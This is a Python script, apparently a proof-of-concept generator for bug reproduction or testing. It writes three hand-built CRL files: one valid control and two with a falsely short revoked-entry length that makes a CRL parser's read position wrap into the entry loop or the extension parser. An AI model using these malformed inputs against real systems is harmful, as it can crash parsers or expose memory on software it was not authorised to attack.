#!/usr/bin/env python3
"""CRL inputs for the revoked-certificate entry accounting (crl.c:1124).  argv[1] = output directory.
  crl_revoked_ok.der          one revoked entry whose SEQUENCE declares its 18 bytes (control)
  crl_revoked_wrap_loop.der   the entry declares 3 bytes but holds 18; the list declares 20:
                              after the entry the parser's position wraps and the loop over the
                              entries reads there
  crl_revoked_wrap_ext.der    the same entry, the list declares 5: the loop ends and the extension
                              parser is entered with the wrapped position
Built by hand; the signature is not checked by the parser."""
import os, sys
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from common import tlv, OID

out = sys.argv[1]
os.makedirs(out, exist_ok=True)

sha256rsa = tlv(0x30, OID("2a864886f70d01010b") + b"\x05\x00")
name = tlv(0x30, tlv(0x31, tlv(0x30, OID("550403") + tlv(0x13, b"poc-crl-issuer"))))
crlnum = tlv(0x30, OID("551d14") + tlv(0x04, tlv(0x02, b"\x01")))
entry = tlv(0x02, b"\x01") + tlv(0x17, b"260101000000Z")            # serial, revocationDate: 18 bytes
assert len(entry) == 18

def crl(declared_entry, declared_list):
    revoked = bytes([0x30, declared_list]) + bytes([0x30, declared_entry]) + entry
    tbs = tlv(0x30, sha256rsa + name + tlv(0x17, b"260101000000Z") + tlv(0x17, b"300101000000Z")
              + revoked + tlv(0xA0, tlv(0x30, crlnum)))
    return tlv(0x30, tbs + sha256rsa + tlv(0x03, b"\x00" + bytes([0x41]) * 256))

files = {"crl_revoked_ok.der": crl(18, 20), "crl_revoked_wrap_loop.der": crl(3, 20),
         "crl_revoked_wrap_ext.der": crl(3, 5)}
for f, b in files.items():
    open(os.path.join(out, f), "wb").write(b)
    print(f, len(b), "bytes")
